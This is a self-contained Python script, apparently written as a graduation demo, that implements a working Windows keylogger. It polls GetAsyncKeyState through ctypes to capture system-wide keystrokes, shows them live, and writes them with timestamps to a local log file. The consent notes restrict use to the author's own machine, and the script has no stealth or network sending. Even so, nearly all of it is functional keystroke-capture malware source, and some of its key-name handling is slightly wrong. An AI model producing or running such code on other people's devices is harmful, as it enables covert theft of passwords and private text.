#!/usr/bin/env python3
"""
keylogger_win_demo.py — REAL-TIME keystroke capture demo (Windows, YOUR OWN machine).

Why this version: it uses only the Windows API via ctypes (GetAsyncKeyState).
That means it works with ZERO pip installs and ZERO internet. Built-in Python only.

What it does:
  * Captures keystrokes in real time and PRINTS them live to the console.
  * Saves every keypress to a timestamped log file (keystrokes_<timestamp>.log).
  * Handles letters, numbers, symbols, space, Enter, and shows special keys.

SCOPE / CONSENT: This is for your graduation demonstration. Capture YOUR OWN typing
only, on YOUR OWN computer. Do not use it on anyone else's device.

Run:
    python keylogger_win_demo.py            # live capture, prints to console
    python keylogger_win_demo.py --duration 15   # auto-stop after 15 seconds

Stop: press ESC (or Ctrl+C).
"""

import argparse
import ctypes
import sys
import time
from datetime import datetime
from pathlib import Path

user32 = ctypes.windll.user32
kernel32 = ctypes.windll.kernel32

# Virtual-key codes to character mapping (US layout) for the demo.
# Keys not in this map are shown as their virtual-key name.
SHIFT_CODES = {
    0x30: ')', 0x31: '!', 0x32: '@', 0x33: '#', 0x34: '$', 0x35: '%',
    0x36: '^', 0x37: '&', 0x38: '*', 0x39: '(',
    0xBA: ':', 0xBB: '+', 0xBC: '<', 0xBD: '_', 0xBE: '>', 0xBF: '?',
    0xC0: '~', 0xDB: '{', 0xDC: '|', 0xDD: '}', 0xDE: '"',
}
BASE_CODES = {
    0x30: '0', 0x31: '1', 0x32: '2', 0x33: '3', 0x34: '4', 0x35: '5',
    0x36: '6', 0x37: '7', 0x38: '8', 0x39: '9',
    0x41: 'a', 0x42: 'b', 0x43: 'c', 0x44: 'd', 0x45: 'e', 0x46: 'f',
    0x47: 'g', 0x48: 'h', 0x49: 'i', 0x4A: 'j', 0x4B: 'k', 0x4C: 'l',
    0x4D: 'm', 0x4E: 'n', 0x4F: 'o', 0x50: 'p', 0x51: 'q', 0x52: 'r',
    0x53: 's', 0x54: 't', 0x55: 'u', 0x56: 'v', 0x57: 'w', 0x58: 'x',
    0x59: 'y', 0x5A: 'z',
    0xBA: ';', 0xBB: '=', 0xBC: ',', 0xBD: '-', 0xBE: '.', 0xBF: '/',
    0xC0: '`', 0xDB: '[', 0xDC: '\\', 0xDD: ']', 0xDE: "'",
    0x20: ' ',
}
SPECIAL = {
    0x0D: '<ENTER>', 0x09: '<TAB>', 0x1B: '<ESC>', 0x08: '<BACKSPACE>',
    0x2E: '<DEL>', 0x25: '<LEFT>', 0x27: '<RIGHT>', 0x26: '<UP>',
    0x28: '<DOWN>', 0x24: '<HOME>', 0x23: '<END>', 0x21: '<PGUP>',
    0x22: '<PGDN>', 0x10: '<SHIFT>', 0x11: '<CTRL>', 0x12: '<ALT>',
    0x1B: '<ESC>',
}
# keys we will NOT echo (modifiers etc.) to keep the demo clean on-screen
SILENT = {0x10, 0x11, 0x12, 0x14, 0x5B, 0x5C, 0xA0, 0xA1, 0xA2, 0xA3}

LOW_BYTE = 0x00FF
HIGH_BIT = 0x8000


def is_down(vk: int) -> bool:
    """True if the key is currently held down."""
    return bool(user32.GetAsyncKeyState(vk) & HIGH_BIT)


def prev_was_down(prev, vk: int) -> bool:
    return bool(prev & HIGH_BIT)


def key_char(vk: int) -> str:
    """Return a display string for a virtual key code."""
    if vk in SILENT:
        return None
    if vk in SPECIAL:
        return SPECIAL[vk]
    if vk in SHIFT_CODES and is_down(0x10):  # shift held
        return SHIFT_CODES[vk]
    if vk in BASE_CODES:
        return BASE_CODES[vk]
    # get the name from Windows for unknown keys
    name = ctypes.create_unicode_buffer(64)
    user32.GetKeyNameTextW((vk << 16), name, 64)
    return name.value if name.value else f"<VK:{vk}>"


def main():
    parser = argparse.ArgumentParser(description="Real-time keystroke capture demo (Windows, your own machine).")
    parser.add_argument("--duration", type=int, default=None,
                        help="Optional: stop automatically after N seconds.")
    parser.add_argument("--out", default=None,
                        help="Optional: output log filename.")
    args = parser.parse_args()

    if args.out:
        log_path = Path(args.out)
    else:
        stamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        log_path = Path(f"keystrokes_{stamp}.log")

    print("=" * 62)
    print("  REAL-TIME KEYSTROKE CAPTURE DEMO  (Windows, your own machine)")
    print("=" * 62)
    print("  What you type will appear here LIVE and be saved to a log.")
    print("  This captures YOUR OWN typing on YOUR OWN computer only.")
    print(f"  Log file: {log_path}")
    print("  Press  ESC  to stop.\n")
    if args.duration:
        print(f"  (auto-stop in {args.duration}s)\n")

    prev = {vk: 0 for vk in list(BASE_CODES) + list(SHIFT_CODES) + list(SPECIAL)}
    start = time.time()

    with open(log_path, "a", encoding="utf-8") as fh:
        while True:
            for vk in prev:
                state = user32.GetAsyncKeyState(vk)
                if (state & HIGH_BIT) and not (prev[vk] & HIGH_BIT):
                    ch = key_char(vk)
                    if ch is None:
                        continue
                    line = f"[{time.strftime('%H:%M:%S')}] {ch}"
                    print("    " + line)
                    fh.write(line + "\n")
                    fh.flush()
                prev[vk] = state

            if is_down(0x1B):  # ESC to stop
                print("\n[*] Stopped.")
                break
            if args.duration and (time.time() - start) > args.duration:
                print("\n[*] Time up. Stopped.")
                break
            time.sleep(0.01)


if __name__ == "__main__":
    main()
